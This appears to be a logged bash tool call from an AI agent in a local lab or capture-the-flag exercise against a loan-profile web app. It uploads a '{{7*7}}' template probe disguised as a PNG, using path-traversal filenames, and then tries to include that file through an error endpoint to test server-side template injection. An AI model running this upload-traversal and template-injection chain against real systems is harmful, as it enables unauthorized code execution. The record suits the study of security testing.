# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"尝试带子目录文件名上传，把模板写进 static/templates 后用 error_type 包含","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 printf '{{7*7}}' \u003e tpl.html \u0026\u0026 echo '--- body of ../ filename 400 ---' \u0026\u0026 curl -s -b cj.txt -F 'name=John' -F 'lastname=Doe' -F 'email=john@example.com' -F 'loan_amount=10000.0' -F 'loan_term_months=60' -F 'monthly_payment=212.47' -F 'image_profile=@/tmp/tpl.html;filename=../x.html;type=image/png' http://127.0.0.1:32931/update_profile; echo; echo '--- upload templates/sstipoc.html ---' \u0026\u0026 curl -s -o /dev/null -w 'HTTP %{http_code}\\n' -b cj.txt -F 'name=John' -F 'lastname=Doe' -F 'email=john@example.com' -F 'loan_amount=10000.0' -F 'loan_term_months=60' -F 'monthly_payment=212.47' -F 'image_profile=@/tmp/tpl.html;filename=templates/sstipoc.html;type=image/png' http://127.0.0.1:32931/update_profile \u0026\u0026 curl -s -b cj.txt http://127.0.0.1:32931/profile | grep -n 'img src'; curl -s -o /dev/null -w 'GET /static/templates/sstipoc.html -\u003e %{http_code}\\n' http://127.0.0.1:32931/static/templates/sstipoc.html; curl -s -b cj.txt --get --data-urlencode 'error_type=sstipoc.html' --data-urlencode 'error_message=x' 'http://127.0.0.1:32931/error' | sed -n '25,38p'","timeout":60},"identifier":"upload_into_templates_dir"}
```

